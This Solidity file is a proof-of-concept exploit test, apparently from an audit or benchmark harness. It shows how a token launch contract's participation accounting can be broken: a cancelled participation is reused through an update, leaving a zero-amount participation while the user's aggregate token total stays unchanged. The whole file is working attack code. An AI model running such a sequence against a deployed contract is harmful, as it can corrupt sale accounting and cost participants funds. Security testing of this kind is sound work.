// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Types.sol";

contract Exploit_128_L03_r2 is ExhibitHarness {
    address internal attacker;
    bytes32 internal userId;
    uint256 internal minAmount;

    function exploit() internal override {
        _impact("token_decimals", 18);

        attacker = address(0xBEEF);
        userId = keccak256("exploit-user");
        _attacker(attacker);
        _measureToken(address(currency));

        _setupLaunchGroup();

        minAmount = 500 * 10 ** uint256(launch.tokenDecimals());

        _fundAttacker();
        _approveAttacker();

        bytes32 idA = keccak256("A");
        bytes32 idB = keccak256("B");
        bytes32 idC = keccak256("C");
        bytes32 idD = keccak256("D");

        _participate(idA, minAmount);
        _cancel(idA);
        _participate(idB, minAmount);

        // Reuse the zeroed participation A to create a second active participation C.
        _update(idA, idC, minAmount);

        // Now B and C are both active at minAmount. Update B to zero.
        _update(idB, idD, 0);

        ParticipationInfo memory zeroInfo = launch.getParticipationInfo(idD);
        assertEq(zeroInfo.userId, userId, "zero participation userId mismatch");
        assertEq(zeroInfo.tokenAmount, 0, "participation was not reduced to zero");
        assertEq(
            launch.getUserTokensByLaunchGroup(testLaunchGroupId, userId),
            minAmount,
            "aggregate user tokens should still equal min"
        );
    }

    function _fundAttacker() private {
        vm.prank(user1);
        currency.transfer(attacker, 2000 * 10 ** uint256(launch.tokenDecimals()));
    }

    function _approveAttacker() private {
        vm.prank(attacker);
        currency.approve(address(launch), type(uint256).max);
    }

    function _participate(bytes32 participationId, uint256 tokenAmount) private {
        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: participationId,
            userId: userId,
            userAddress: attacker,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));
        vm.prank(attacker);
        launch.participate(request, signature);
    }

    function _cancel(bytes32 participationId) private {
        CancelParticipationRequest memory request = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: participationId,
            userId: userId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));
        vm.prank(attacker);
        launch.cancelParticipation(request, signature);
    }

    function _update(bytes32 prevId, bytes32 newId, uint256 tokenAmount) private {
        UpdateParticipationRequest memory request = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: attacker,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));
        vm.prank(attacker);
        launch.updateParticipation(request, signature);
    }
}
